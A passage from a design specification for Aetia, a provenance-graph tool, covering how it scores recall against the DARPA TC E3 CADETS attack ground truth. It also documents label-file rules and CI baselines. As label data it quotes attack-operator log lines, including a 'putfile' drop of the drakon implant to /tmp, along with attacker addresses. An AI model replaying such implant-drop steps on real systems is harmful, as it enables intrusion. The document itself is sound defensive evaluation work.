a `NOT COVERED` term and a `COVERAGE CONTRADICTED` term whenever those are
non-zero, with the uncovered scenarios then listed **by id** on a line of their
own. The caveat that the figures cover the evaluated scenarios only, and that
the run is **not a result**, fires on any of the three unscored states — a run
that measured 1 of 4 scenarios is not a result whether the other three failed
their anchors or declared themselves uncovered. A declaration is therefore in
that condition while it is deliberately absent from the exit rule: the exit rule
asks whether anything is broken, and a declaration the dataset bore out is not,
while this line asks what the figures cover. Shrinking the denominator instead,
and reporting `scenarios: 1 (1 evaluated)` with exit 0, is precisely the
overclaim the whole of this section exists to prevent.

**The exit rule** is one sentence and lives in §7's table: non-zero if any
scenario is `AnchorFailed`, any scenario is `CoverageContradicted`, any selector
was `malformed`, or any evaluated scenario has `present_resolved == 0`. A
well-formed label matching nothing exits 0 and is reported by name, and so does
a coverage declaration the dataset bore out. Broken machinery must never be able
to masquerade as a bad result.

**Nothing-measured-and-exit-0 is unreachable, and a load-time refusal is what
makes it so.** A label file whose **every** scenario is declared uncovered is
refused by the loader, so zero evaluated scenarios can arise only alongside at
least one `AnchorFailed` or `CoverageContradicted` scenario — and both of those
exit 1. Without that refusal a file could assert that the dataset measures
nothing and the run would print `not measurable` and exit 0: a
successful-looking document over no measurement at all.

**The evaluation document** is the fourth document Aetia writes,
`schema_version` **4** (§7) — 1 → 2 for the two coverage statuses a
scenario can now carry and the two counts the aggregate gained with them,
2 → 3 for the anchor provenance that closed §6's reproducibility gap, and 3 → 4
for the `host` of each anchor and listed label. It is
deterministic by construction — integers, strings and booleans only, no float,
no wall-clock reading, no run duration, no iteration count — and identical
inputs on the same machine produce a byte-identical document. It records
snapshot identity, label-file identity, methodology, and — per scenario —
every anchor as a structured record.

**An anchor record carries the query, not a label for it.** `kind`,
`selector` and `host` say what was asked; `targets` says what the selector resolved to,
one entry per node, each with the `entity` it walked from and `observed_at_ns`,
the bound that walk ran under. `methodology.budgets` states the budget once —
`unlimited`, constant by construction, since `reach` admits no other and a
budgeted anchor would truncate the closure and silently depress recall.

Three details of that shape are deliberate. The **entity**, not the node id,
because node ids renumber on every rebuild and a document keyed to one would
stop identifying the same node after a rebuild of the same input. The time as
**integer nanoseconds**, where the query document spells the same value as RFC
3339: `format_rfc3339` lives in `aetia-cli`, which `aetia-eval` must not depend
on (§1), and `aetia-model` holds data contracts only — and the integer is a
literal `--at` argument, since `--at` accepts both spellings. The text
renderer, which has the formatter, shows both. And **targets only on an
evaluated scenario**: a target is the provenance of a figure, so a scenario
whose anchors failed, or that declared itself outside the dataset's coverage,
carries none — any closure taken before a failure is discarded, and reporting
it would imply a measurement that was never published.

An observation time is a timestamp, and recording one does not weaken the
determinism above. It is read out of the graph's own records, so the same
snapshot and label file yield the same value on every machine and every run.
The ban was always on wall-clock and run-duration figures, and it is now spelt
that way in `report.rs`, whose earlier wording read as a ban on the type and
would have blocked what §6 required.
Identity has two halves. The **semantic** half is the one that matters and is
free: `source_name`, `adapter_version`, node and edge counts and `deduped`,
straight from the snapshot's own report block, which tells a reader which
*build* produced the figures. The **byte** half is a 64-bit FNV-1a
**fingerprint, not a digest** — the workspace has no hashing and
`std::hash::DefaultHasher` is explicitly unstable across Rust releases while
this project pins the channel and not a version (§3's dependency policy). Its
algorithm is written out in a doc comment, it is checked against the published
FNV test vectors, it is named `*_fingerprint` so nothing claims to be
cryptographic, and it exists to notice that an input changed rather than to
resist anyone changing one deliberately. It is computed by streaming the file in
64 KiB chunks, because a real snapshot is ~160 MB and the mmap already holds it.

**Testing is fixture-scale first.** The machinery is covered by `cargo test`
without the E3 snapshot, which lives outside the repository and is regenerable
rather than committed: a small label file over the `wget-drop` fixture graph —
itself modelled on §3.1's exploit source — exercises loading, resolution, the
recall arithmetic, the absence assertions and every failure mode. **The real run
is a documented manual gate**, like §10's, and it has now been run once.

**It was run against the default deduplicated build, not the `--no-dedupe` one
§10's ingest half used, and the choice is settled by evidence rather than by
preference.** Every figure `aetia eval` reports is build-independent:
`result_size` is the length of a closure over a set of **nodes**, and recall
resolves labels to nodes, while the collapse removes only **edges**. §5
measures precisely that, on this dataset and on this very path — `why
path:/tmp/vUgefal` returned, as measured then, the same 7,296 nodes, 1,105
roots and 11 severed frontiers in either build. So §10's `--no-dedupe`
instruction governs the ingest half's **edge** counts and does not govern this
half; the deduplicated build is additionally what a user gets by default, and
160 MB rather than 292 MB.

### The label file

Aetia-owned, **JSON**, committed as a fixture under `eval/`, keyed by
**selector** — `path:`, `pid:`, `addr:` or `uuid:` — because that is what the
graph can resolve: the report names paths, pids and addresses and never a CDM
uuid. A `node:` selector is refused deliberately, because node ids renumber on
every rebuild and a label keyed to one would silently rot. Selectors are
**strict** here, unlike the query CLI where a bare argument means `path:`: a
label file must distinguish "your selector is wrong" from "the trace lacks this
entity", and lenient parsing turns a typo into a valid selector matching
nothing.

**JSON rather than TOML, and this document had already settled it.** The opening
of this section records that an earlier draft specified `--config bench.toml`
and that it is not implementable — the workspace has no TOML parser and adding
one breaks the no-new-dependency rule of §1 and §3. An earlier draft of the
evaluation design proposed TOML and was wrong for a reason already written down
here. JSON is also the better fit: `serde_json` is a dependency already, the
loader reuses the same derive machinery as every other document, and the
provenance fields become **contract** rather than comments. A comment cannot be
validated; a required field can.

```json
{
  "schema_version": 3,
  "dataset": {
    "name": "darpa-tc-e3-cadets",
    "source": "TC_Ground_Truth_Report_E3_Update.pdf",
    "sections": ["3.1", "3.8", "3.13", "3.14"]
  },
  "scenarios": [
    {
      "id": "3.1",
      "date": "2018-04-06",
      "name": "nginx backdoor, drakon in memory",
      "entities": [
        {
          "selector": "path:/tmp/vUgefal",
          "as_written": "F1>putfile ./deploy/archive/drakon.freebsd.x64_139.123.0.113 /tmp/vUgefal",
          "role": "payload",
          "outcome": "present",
          "note": "the report's own text, our reading of it, and why"
        }
      ],
      "anchors": [
        { "kind": "why", "selector": "path:/tmp/vUgefal" },
        { "kind": "descendants", "selector": "path:/tmp/vUgefal" }
      ]
    }
  ]
}
```

**Every label records the report's text verbatim in `as_written`, our
interpretation in `selector`, and the reason in `note`.** A label whose two
fields differ is visibly a judgement rather than a fact, and the source needs
that: §3.1 writes `/tmp/vUgefal` while §3.8 and §3.13 write `rm vUGefai` —
different capital, different final letter — which is the operator's own log
mistyped. **The judgement travels with the input, not with the figure.** `note`,
`as_written`, `role` and `from_figure` are read by the loader and live in the
label file; the evaluation document carries **none** of them. What it carries is
the selectors by name — unresolved, missed, falsely present, malformed — so a
reader who meets a selector in the document looks its reasoning up one file
away, in the committed `eval/cadets-e3.json`. §11 records the consequence in the
terms the code supports: the scorer does not read notes, so nothing a note says
can change a score or travel into the output. `from_figure` marks a label
resting on a human reading a figure. Every struct carries
`deny_unknown_fields`, so a misspelt
`note` or `from_figure` is refused instead of silently vanishing — the format
exists to make judgements visible, and a typo that erases one defeats it. A
`schema_version` is read from the raw JSON **before** the typed conversion, so a
file from a future schema is refused as a version rather than misdiagnosed as
corrupt. A label set with no scenarios, a scenario with no anchor, a set with no
entities in any **covered** scenario, a selector repeated in one scenario, a
selector labelled both present and absent, a selector given both with a host and
without one, a coverage declaration without its
note, a note without its declaration, and a file declaring every scenario
uncovered are each refused by name: a file that cannot mean one thing must not
be scored at all. The order is part of the contract — read, parse, version,
non-empty, anchors, entities, duplicate and contradictory selectors, then
coverage — and this project does **not** migrate a label file forward: a
`schema_version` of 1 or 2 is refused by the same strict `!=` that refuses one from
the future.

**`host` confines an anchor or an entity to one machine.** It is optional, and without
it a selector matches on every host. The name is compared as `--host` compares it,
ignoring ASCII case, and a node whose host is unknown is on none. One selector on two
hosts is two labels. The same selector with a host and without one is refused, since the
second already covers the first. Two spellings of one Windows path are the same selector
here, and are refused as one listed twice.

**A host the snapshot lacks leaves the scenario unscored,** as an anchor that matches
nothing does, and the run exits 1. The error names the host and those the snapshot has.
It is not counted as an unresolved label, because a misspelt host matches nothing, and
for an `absent` label that would be a confirmed absence nobody checked. In a scenario
declared absent from the dataset only the anchors are resolved, so only their hosts are
checked.

**`coverage` is `expected` | `absent_from_dataset` and is a claim about the
dataset, not about the graph.** It defaults to `expected`, so an undeclared
scenario means exactly what it meant before `schema_version` 2, and a declaring
scenario looks like this:

```json
{
  "id": "3.8",
  "coverage": "absent_from_dataset",
  "coverage_note": "exact-string counts over the three raw Avro inputs give /tmp/grain zero occurrences"
}
```

`coverage_note` is **required** when the declaration is made and **forbidden**
otherwise: a claim that a dataset omits a scenario must carry the evidence for
it, evidenced the way §9's own counts are evidenced, and a note beside no
declaration is either a leftover from a reverted declaration or a declaration
someone forgot to make. Both are refused at load, by scenario name.

**The declaration is an assertion the scorer checks, never an exemption that
suppresses.** A declared-uncovered scenario still has every anchor resolved,
before any closure is taken. If all of them match no node the declaration holds
and the scenario is scored by nothing. If **any** one of them resolves, the
declaration is wrong about this dataset — a label-file defect that exits 1 and
names the resolving anchor — so a declaration cannot rot silently when someone
later builds a snapshot the scenario is in fact present in. The asymmetry (all
to hold, any to contradict) is deliberate, because the closure is a **union**
over the anchors: one resolvable anchor means there is a closure to take. This
mirrors `absent` one level up — `absent` is a labelled expectation of
non-presence for an entity, and this is a labelled expectation of non-resolution
for a scenario's anchors.

**A coverage declaration excuses a dataset gap and nothing else.** A malformed
or unsupported anchor selector in a declared-uncovered scenario is still an
anchor failure, exactly as it is in any other scenario. The hazard the field
carries is the one this section refused once already in another form: a scenario
that can excuse itself is a scenario a transcriber could use to hide a real
anchor failure, exactly as an `expected_reachable` flag could excuse a real
miss. What holds it in place is that the declaration is checked rather than
trusted, that it needs its evidence in writing, that the scenario stays visible
by id in the output with the count it belongs to unshrunk, and that the run
still says it is not a result.

**`role` is descriptive and scores nothing**: `entry`, `payload`, `c2`,
`artifact`, `target`.

**`outcome` is `present` | `absent` and describes the entity's expected
presence, not the operation's result.** This is the correction of an earlier
rule that read "a failed operation implies the entity is absent", which is
**wrong for failed deletions**: `rm vUGefai (failed)` means the file is **still
there**, because §3.1 created it and a deletion that fails leaves the file where
it was. The marker qualifies the `rm`, not the file. The one case in which a
failure marker does imply absence is a failed **creation** —
`putfile … sendmail (failed)` in §3.8, the label file's only `absent` label —
because
there the failed operation *is* the entity's creation. An unknown `outcome`
value, including the superseded
`created` and `attempted`, is refused by serde, so a pre-rename file fails
loudly instead of scoring every label at the wrong polarity.

**`absent` is scoped to the scenario's closure, and total absence is the thing
the scorer cannot assert.** An absence is defeated only by a matching node
*inside* that scenario's closure; a selector that matches no node at all, and a
selector whose every matching node lies outside the closure, are both recorded
as **confirmed absent** (`score.rs`, pinned by
`an_absent_entity_that_resolves_but_is_outside_the_closure_is_confirmed_absent`).
So a confirmed absence is evidence that the entity **is not in this
explanation**, and never that it does not exist — which is weaker than it looks
and must not be quoted as the stronger claim. §11 keeps the stronger assertion
deferred for exactly that reason. The label file's one `absent` label is the
case where the two readings coincide: §3.8's `path:/tmp/sendmail` comes from a
`putfile` the report marks `(failed)`, and a file the report says was never
created would be absent from the closure and absent everywhere alike, so
nothing is **expected** to turn on the distinction there — itself a reading of
the report, not a measurement of the trace. Strengthening the check — a label that asserts absence from
the whole trace, and a scorer that can tell the two apart — is **deferred and
needs its own design pass** (§11), not a defect of what shipped.

**Inferences are recorded on the label that produced them, never applied
globally.** A second superseded rule said a bare `putfile` destination is
`/tmp`-relative, generalising from §3.13's `font`; it is **false** —
§3.13's `netlog` and `sendmail` resolve to `/var/log/…`, which the report writes
out. Each bare destination was resolved from its own corroborating line instead,
and the working directory of one operator console appears to move mid-session
with no `cd` recorded. The weakest such inference is named in its own `note`.

**Anchors are `why | ancestors | descendants | impact`**, several per scenario,
and their closures are unioned. The kind is load-bearing twice over. It selects
the observation time — backward kinds (`why`, `ancestors`) take
`default_observation_time`, the target's last activity; forward kinds
(`descendants`, `impact`) take `default_forward_observation_time`, the source's
first — and a backward time on a forward query returns an empty closure
*silently*, which would read as a retrieval failure rather than an error. And it
is rendered beside the selector as `kind:selector`, because `why:path:/x` and
`descendants:path:/x` measure two different sets and a figure cannot be
interpreted without knowing which.

**A single backward anchor per scenario cannot be enough, and the argument is
structural rather than measured.** A backward closure admits ancestors of its
target and nothing else. A labelled entity that is a *sibling* of the anchor —
written by the same parent process — or a *descendant* of it is therefore
outside every backward closure the scenario could take, however the graph turns
out: no choice of `why` anchor reaches it, and a scenario whose labels are
mostly siblings of its one honest anchor would report a recall describing the
anchor's direction rather than the tool. That is why the forward kinds exist and
why the committed label file anchors §3.13 and two other scenarios forward as
well as backward. **The argument remains an argument and not a measurement**,
because the gate's run could evaluate only §3.1 — 1 of 4 scenarios — and §3.1
is anchored both ways on the same path, so its 7 of 7 is a figure for the
**union** of the two closures and not for either direction alone. The three
scenarios whose labels most needed the forward kinds, §3.13 above all, were
never evaluated (§10), so no figure compares the two arrangements and none is
stated.

**Recall is per scenario, scored against that scenario's own anchors.** An
entity from §3.14 has no business in §3.1's closure and must not be expected
there. The aggregate is the fold over evaluated scenarios, reported with its
composition rather than as a bare number.

**The label file is an input schema, versioned independently of the four
documents Aetia writes** (§7), now at **3**: 1 → 2 for `coverage` and
`coverage_note`, and 2 → 3 for `host`.
The eval document moved 1 → 2 in the first of those changes, for two statuses and two
counts of its own; §7 records why that is coincidence rather than coupling, and
that the snapshot `FORMAT_VERSION` did not move at all.

**The `uuid`-keyed placeholder that stood here is deleted, not updated**, and
the wrong prediction is worth more as a record than as a quiet correction. This
section used to carry a TOML sketch keyed by `uuid` and predicted it would need
"one revision once the official TC E3 ground-truth documentation has been read".
What it needed was **replacement**: the report contains no UUIDs, so the key was
unusable; the format was TOML, which this project cannot parse; and the sketch's
`expect_contains` / `expect_absent` arrays put the expectations in the query
rather than on the entity, where the provenance of each judgement has to live.
Nothing of it survives but the `role` vocabulary.

### What this ground truth can support, and what it cannot

**The transcription, as committed.** 36 labels across **four** scenarios — §3.1
seven, §3.8 six, §3.13 fifteen, §3.14 eight — of which 35 are `present` and one
`absent`, under seven anchors (four `why`, three `descendants`). An earlier
estimate of "forty-odd labels" was made from raw interaction lines without
separating paths from addresses; **36 is the number**, and §4.1 of the report is
omitted.

**What the published trace actually covers: 1 of the 4 transcribed scenarios.**
The gate's run (§10) evaluated §3.1 and reported §3.8, §3.13 and §3.14
`NOT EVALUATED`, each because its anchor path matches no node in the graph. That
was diagnosed against the **raw Avro inputs** rather than inferred from the
snapshot. Exact-string counts over the three files give §3.1's two `path:`
labels — `/tmp/vUgefal` **7** and `/var/log/devc` **4**, both of which resolved
— against `/tmp/grain`, `/tmp/XIM`, `/tmp/done.so` and `/tmp/pEja72mA` at
**zero** each. Corroborated on the distinctive names of the later engagement
days: `vUgefal` 849 occurrences and `devc` 1,784 against `tmux-1002`,
`minions`, `netlog`, `eWq10bVcx`, `memhelp.so` and `microapt` at **zero** each.

**The precise claim, and not one inch past it: the published CADETS E3 trace
contains none of the later days' attack artifacts.** What is **not** established
is that the trace holds no records after 2018-04-06. Benign activity may well
extend further and nothing measured here says otherwise, so this finding may
never be shortened into a statement about where the trace stops.

**A generic string is where a false corroboration comes from, so four were
checked at full path.** `eraseme` matches 6,237 times, but §3.14's file is not
among them: the hits are `/usr/home/user/eraseme` (5,975) and
`/home/user/eraseme` (66) from a benign `mkdir`, while `/tmp/eraseme` has
**zero**. Three of the anchor names are the same shape — bare `grain` matches
411 times, `minion` 1,905 and `XIM` 54, and every one of those is a SaltStack or
X11 artifact (`salt/grains/core.py`, `/var/log/salt/minion`, `/tmp/.XIM-unix`)
rather than the attack file. `/tmp/.XIM-unix` is the sharpest of them: a trace
that contains an `XIM` path under `/tmp` and still contains no `/tmp/XIM`. The
counts above are therefore full paths, because a full path is what an anchor
carries.

**This is a property of the dataset, not of Aetia and not of the
transcription.** Aetia retained everything the trace contained: 7 raw
occurrences of `/tmp/vUgefal` becoming one node, and 4 of `/var/log/devc`
becoming one, is **string interning** — one entry per distinct path — and not
loss. The transcription was correct too: **zero malformed selectors** across all
36 labels, which was the pre-registered failure condition for the label file and
did not occur. The three failing anchors are honest readings of the report; what
is missing is the days they describe.

**Both halves of that were confirmed against the snapshot without going through
`aetia eval`.** On the rebuilt snapshot, `aetia why path:/tmp/vUgefal` and
`aetia why path:/var/log/devc` each report **1 match** — the interning, measured
rather than inferred — while `path:/tmp/grain`, `path:/tmp/XIM`,
`path:/tmp/done.so` and `path:/tmp/pEja72mA` each exit **2**, §7's "selector
matched nothing". So the anchor failures are a fact about the graph by two
independent routes, and the zero counts above are a fact about the input the
graph was built from.

**So `aetia eval` would exit 1 against this dataset permanently, and the field
that changes that is now used here.** Three scenarios will fail their
anchors forever against this trace, and the exit rule makes any `AnchorFailed`
scenario non-zero — which is the standing red that refusing to fabricate an
anchor for §4.1 was meant to prevent, arriving from the other direction. The
difference is that these anchors are honest and it is the dataset that does not
cover them. The label schema now carries `coverage` for exactly this
(`schema_version` 2, documented above): a scenario may declare itself
`absent_from_dataset` with its evidence in `coverage_note`, and it is then
scored by nothing, counted as neither evaluated nor anchor-failed, and left out
of the exit rule — while staying visible by id, inside an unshrunk scenario
count, under a run that still says it is not a result. The declaration is
checked rather than trusted: the scorer resolves the anchors anyway, and one
that resolves contradicts the declaration and exits 1.

**The committed `eval/cadets-e3.json` now declares §3.8, §3.13 and §3.14
`absent_from_dataset`, and the gate exits 0.** That was an editorial decision
about the ground truth rather than a consequence of the schema, and it was taken
deliberately and separately from the field that made it expressible. Each
scenario carries its evidence in its own `coverage_note`: the zero full-path
counts, the snapshot fingerprint they were verified against, and the
generic-string trap that would make a careless substring check contradict
them — `grain` matching SaltStack, `XIM` matching only `/tmp/.XIM-unix`.

**What the declaration required, and what no earlier run had established.**
`score_with` returns at the **first** anchor that fails, so the gate's own
document named one failing anchor per scenario and said nothing about the
others. §3.13's two anchors share a selector and §3.8 has one, so for those the
gate's finding was already complete — but §3.14's second anchor is a *different*
path, `path:/tmp/pEja72mA`, which that run never resolved. Since `NotCovered`
requires **every** anchor to resolve to nothing and one resolving anchor yields
`CoverageContradicted` and exit 1, the declaration could not be written from the
gate's output. All seven committed anchors were therefore resolved individually
against the snapshot: §3.1's two match, and the other five each exit 2,
`/tmp/pEja72mA` among them.

**Exit 0 is not a better figure; it is the same figure without a standing red.**
The recall is what it was — 7 of 7, in 1 of 4 scenarios — the three declared
scenarios stay listed by id inside a scenario count that still reads 4, and the
run still prints that it is not a result. What changed is that a permanent,
uninformative failure no longer masks a real one. And because the declaration is
checked rather than trusted, a future snapshot that does contain those paths
contradicts it and exits 1 rather than quietly going on being skipped: the
declaration is a statement about **this dataset**, evidenced the way the counts
above are evidenced, and never a prediction about the graph.

**Some misses are not retrieval failures, and this belongs beside the figure
rather than under it.** A labelled entity can be a sibling or a descendant of
every honest anchor a scenario has, and therefore unreachable from any of them
by construction. The transcription recorded that judgement **on each label's own
`note`**, naming the direction it would have to be reached from — but the
judgement is a reading of the ground-truth report rather than a measurement of
the graph, so **this section states no count of it**, per §10's prohibition. What
it states is the category. §3.13 is where it bites hardest: some of its labelled
files appear in that section only on an edge of the nginx worker — some as drops
of one operator console, others only as that console's cleanup `rm` targets,
their own notes saying which. Either way they are siblings of the anchor rather
than its ancestors, and the report gives nginx no pid and no binary path in any
CADETS section, so no selector for it exists and no honest anchor stands above
them. Read without this paragraph, §3.13's recall would read as Aetia having
missed those entities. It would not have.

**There is deliberately no computed ceiling and no per-entity prediction
field.** "Reachable in principle" is a transcriber's judgement about the real
graph, not a computed property of it, and an `expected_reachable` flag per
entity would let a transcriber excuse a real miss **in advance**. Prose a reader
must read beats a number a transcriber can set. The misses stay named in the
output, and this is the paragraph that explains the category.

**Some misses are permanent and expected**, and they are the price of a
correction. `path:/tmp/vUgefal` is labelled `present` in both §3.8 and §3.13
because `(failed)` qualifies the `rm` and not the file. Neither label is
**expected** to be reachable from its own section's anchors — on the typo
reading no edge there names that path at all, and on the other reading the
unlink is an *outgoing*
edge of the nginx worker, which makes the path a sibling of every anchor those
sections have. So **doing the correct thing can only make the eventual figure
worse**, and what the correction bought is worth stating precisely, because the
scorer's absence is closure-scoped. Had those labels stayed `absent`, each would
be **expected to come back confirmed absent**: the path is expected to lie
outside those scenarios' closures on either reading, and the scorer confirms an
absence whenever no matching node is inside the closure — the second half of
that is code (`score.rs`), the first half a reading of the report. The old labels would have taken a free credit for an entity's
not being somewhere it could never have been, and nothing in the output would
have flagged it. So the trade is expected misses, named in the output, for silent
spurious confirmations — a loud finding in place of a quiet unearned one, which
is the better side of the trade and the opposite of a false presence. It is
stated here because a later reader would otherwise file the misses as bugs. A
miss is honest about one unreachable label; a spurious confirmation inflates the
absence evidence and says nothing. **Neither of the two labels was in fact
scored**: §3.8 and §3.13 both came back `NOT EVALUATED` (§10), so the expected
misses this paragraph describes have never appeared in any output and remain a
prediction. The same holds for the file's one `absent` label, §3.8's
`path:/tmp/sendmail`: no absence has yet been exercised against real data.

**§4.1 is omitted, and the reason is a tautology rather than an absence.** The
section has two candidate selectors — `addr:62.83.155.175` and
`addr:128.55.12.167:25` — and **they resolve to the same netflow node**, the
inbound SMTP connection, so any anchor-and-label pair built from them scores
1 of 1 **by construction**, since a closure contains its own start node. That is
a tautology wearing a measurement's clothes, which is worse than an omission.
§4.1 also has no path and no pid anywhere: unlike every §3 section it carries
Connections only, no Files and no Processes block. The entities an honest anchor
would reach — the smtpd process, the mail spool, the delivered messages — are
named nowhere, and inventing one was refused: a fabricated anchor makes
`aetia eval` exit non-zero **permanently**, masking every real failure behind a
standing one. Three honest anchors have since produced that standing non-zero
regardless, for a reason no transcription choice could have avoided — see the
coverage finding above.

**`addr:` is safe as a label and dangerous as an anchor.** §3.8, §3.13 and
§3.14 share their attacker addresses **verbatim**, down to the same synthetic
local ports, and an `addr:` selector resolves to every node carrying that
address. A forward `addr:` **anchor** would therefore union three days of attack
into one scenario's closure, so `result_size` would stop describing the scenario
and a label could be credited through another day's activity. As a **label** the
same sharing is harmless, because any one matching node inside the closure is a
retrieval — the semantics a re-created path already needs. Sixteen `addr:`
labels are committed; no `addr:` anchor is.

**The report's figures were never consulted, and the rule about them is
satisfied by absence rather than by judgement.** The rule is that a figure may
corroborate a label but never be its sole source, and any label resting on one
is marked `from_figure`. The machine that did the transcription has `pdftotext`
and no `pdftoppm`, `pdfimages` or `pdftocairo`, and the Read tool's PDF
rendering fails, so none of the 21 image XObjects could be rasterised and every
`§x.y.5 Graph` heading extracts with nothing under it. **`from_figure` is false
on every one of the 36 labels.** This costs something: the attack graphs are the
richest per-scenario ground truth in the report, and a figure could settle the
two typo readings that gate §3.13's unreachable siblings. Against **this** trace
the cost is lower than it looks, for a reason that is no comfort: §3.13 cannot
be evaluated here at all, so no reading of its graph would move any figure. The
cost becomes live again on a trace that covers those days.

**The ground truth disagrees with itself, and that bounds what any figure from
it can claim.** The report contradicts itself in several places, and the
contradictions are recorded on the labels they bear on rather than counted here:
a count would rest on a working list that is not in this repository, and a figure
no reader of the repository can check is not stated. What can be checked is in
the PDF itself. The clearest case is §3.14.4.3's
`sshd: connection to 198.115.236.119:80`, a callback that can only have happened
if the injection succeeded —
contradicting §3.14's narrative, its Comments block and its event log, all three
of which say it failed. Several addresses the report names were declined for
cause on grounds like these, each with the reason recorded at the time, rather
than labelled and left to resolve or not.
The structure is also not uniform: §3.13's graph is `§3.13.6`, not
`§3.13.5`, because §3.13.5 is a second Interactions block. A transcription
against this source is a judgement throughout, which is why each judgement is
recorded on the label it produced.

### Continuous integration

GitHub Actions on `ubuntu-latest`, on every push to `main`, every pull
request, and on manual dispatch: `cargo fmt --check`, `cargo clippy --workspace
--all-targets -- -D warnings`, `cargo test --workspace`, then `aetia bench all
--quick` compared against `bench/baselines/quick.json`, with the step required
to print `baseline: matches` — exiting zero is not evidence a comparison
happened, since a run given no `--baseline` also exits zero. The toolchain
comes from `rust-toolchain.toml`, which pins the channel (`stable`) and the
components but **not** a fixed version: CI and local builds each use whatever
stable they have, so a new stable carrying a new lint can fail
`clippy -D warnings` with nothing in this repository having changed. A missing
baseline fails the run, and `UPDATE_BASELINE` is refused outright when `CI` is
set, because blessing there would overwrite the gate instead of running it. `results.json` is uploaded as an artifact so the
machine-dependent figures are inspectable without gating anything.

Platform status: **not currently observed.** `bench/baselines/quick.json` was last
re-blessed for snapshot format 12: `section_bytes.60` went from 456 to 464, and
`section_bytes."92"` and `edges_by_kind.Rename` are new, both zero, because no file of the
synthetic workload has a second name. Before that it was re-blessed for format 11, which
moved three sizes: `section_bytes.60` from
448 to 456, a new `section_bytes."17"` of 800 bytes, the `NodeHost` column, and a new
`section_bytes."91"` of zero, because the synthetic workload has no hosts. Before that
it was re-blessed for snapshot format 8, which added the group identity node, the last
step landing at commit `30b8381`. Three metrics moved: `section_bytes.60` from
312 to 328, because both per-kind arrays in `ReportBlock` grew one slot; a new
`section_bytes."16"` of 800 bytes, the `NodeGid` column, which is 200 nodes of
4 bytes in the quick workload; and two new keys, `nodes_by_kind.Group` and
`edges_by_kind.RunsAsGroup`, both zero, because the synthetic workload emits
neither kind and the per-kind maps are keyed by kind name, so a kind appears as
soon as it exists. Before that the baseline was re-blessed at commit `5c6eb2b`
for snapshot format 7, whose report block gained the three fidelity counters:
`section_bytes.60` moved from 288 to 312. That is the only metric that moved.
The observations described below were made against superseded baselines and do
not transfer. The format 6 re-bless added a `deduped: u64`, moving
`section_bytes.60` from 280 to 288, and that was the only metric that moved
then. The format 5 re-bless added an edge-offset-start section, a new
`section_bytes.25` of 20,200 bytes, and that was the only metric that moved
then. The format 4 re-bless added an input-manifest section, a new
`section_bytes.80` of 16 bytes, and grew `section_bytes.40` from 1511 to 1532
and `section_bytes.41` from 616 to 620; those three were the only metrics that
moved then. The cross-platform observation is recorded
here as history rather than as a live claim, and
`bench/baselines/quick.platform-verified` is absent until a CI run re-earns
it.

Previously observed, against baselines this one supersedes: the file
re-blessed for snapshot format 3 — 200 nodes, six query cases, non-zero
severance — was blessed on Windows and reproduced exactly on `ubuntu-latest`
in run 46275411866, the step printing `baseline: matches` with 200 nodes and
5,049 edges and no metric differing anywhere in the `deterministic` subtree.
The machine-dependent tier differed as it should — 332,008 events/sec and
12.3 MB peak RSS on the runner against 236,288 and 14.6 MB on the blessing
machine — which is the two-tier split doing what it was built for.

Two earlier baselines were separately observed to reproduce: the file blessed
by commit `e7c2120` (run 44939187435, 200 nodes) and the one before it
(PR #1, run 43924041343, 300 nodes). So the property held across **three
distinct blessings**, the third of them across a snapshot format change —
format 3 moved `section_bytes.60` from 272 to 280 and that was the only metric
that moved, on either platform.

That is three observations on one Linux runner, not a proof. The reasons the
design expects it — explicit widths, fixed 64-byte alignment,
insertion-ordered interning, no `usize` in any stored struct — are supported
by runs rather than by argument alone, but a third platform is untested. If a
metric ever differs on another platform, establish whether it is genuinely
platform-dependent and move it to the machine-dependent tier with the reason
recorded. Do not re-bless until it passes: that converts the gate into a
no-op while leaving it green.

**A re-bless resets this paragraph's evidence**, because the paragraph
describes a specific blessed file rather than the format in general. That
condition is machine-checked rather than left to whoever re-blesses:
`bench/baselines/quick.platform-verified` records the digest of the baseline
these figures were observed against, and CI's "Platform evidence is current"
step fails when the committed baseline no longer matches it. The check runs
after the gate, so a deliberate re-bless yields a passing gate and a failing
evidence check — and that run's own log is the proof needed to re-establish
the record. Deleting the evidence file together with this claim is an equally
valid resolution, and CI checks that too: the file may not be removed while
this paragraph still asserts the observation.

The check enforces the claim's validity condition, not the claim. It
establishes that the evidence names the committed artifact; only a CI run
establishes that the evidence is true. The digest is taken with carriage
returns stripped, so a Windows checkout and a Linux runner agree on it.

There are two tiers, not three, and they are the two structs. The gated tier
is every field of `Deterministic`, asserted EXACTLY against committed
baselines in `bench/baselines/`; the recorded tier is every field of
`Measured`, written to `results.json` and never gating a build. This
specification deliberately does not enumerate the members: the comparator
holds no list of fields, and a prose list here would reintroduce exactly the
hand-maintained copy that the design exists to abolish — and would be wrong
already, since an earlier draft of this paragraph omitted the `nodes` and
`edges` totals. Read the structs.

`Config` is in neither tier, which is why `config.deduped` could be added
without a re-bless. `bench/baselines/quick.json` holds the `deterministic`
subtree and nothing else — `config` and `schema_version` are not in the file —
and the comparator diffs that subtree wholesale. So a new `Config` field moves
nothing the gate compares, and neither does the document's `schema_version`
going 1 → 2 for it, nor 2 → 3 for `config.workload`. That last one was
**verified rather than assumed**: `--quick` against the committed baseline
reported `baseline: matches` unchanged across the restructure, which is this
paragraph's claim holding under a change that replaced two `Config` fields
rather than adding one.

`config.workload` is **tagged**, `synthetic` carrying `scale` and `seed` or
`file` carrying the input manifest. Those were two plain fields until a real
input could be measured, at which point leaving them there would have put
`scale: 0` on every real run — a figure that reads as a measurement of an empty
workload. The manifest is the same one `aetia build` records in the snapshot,
read back from what the benchmark wrote, and it is **not** fingerprinted:
`fingerprint_file` lives in `aetia-eval`, which already depends on
`aetia-bench`, so depending back would invert it (§1). The input names and
record counts are the identity that matters for a figure, and the snapshot's
own report carries the rest.

`config.deduped` is **measured, not declared**: it is
`mapped.report().deduped`, read back from the snapshot the benchmark actually
wrote. A constant `false` would have gone on saying `false` if the bench loop
ever started collapsing; this field says what happened, which is the whole
reason for having it.

An earlier draft added a middle tier where performance metrics failed past a
regression threshold. Nothing occupies it: the only metric that is both
performance and deterministic is per-section bytes, and that is better
asserted exactly, because a size change is intended or it is a bug and a
threshold would let drift accumulate silently. A threshold tier arrives with a
metric that needs one.

The results document separates the tiers structurally and the comparator diffs
the whole `deterministic` subtree, never a list of fields — so a new
deterministic metric is gated as soon as it is added, and a baseline written
before a metric existed is a mismatch, not a pass. Baselines are blessed with
`UPDATE_BASELINE=1`, matching `UPDATE_GOLDEN=1` for the golden files. A
missing baseline is an error, never an implicit bless, so a deleted or
mis-pathed file cannot turn the gate green. A baseline belongs to the command that blessed it:
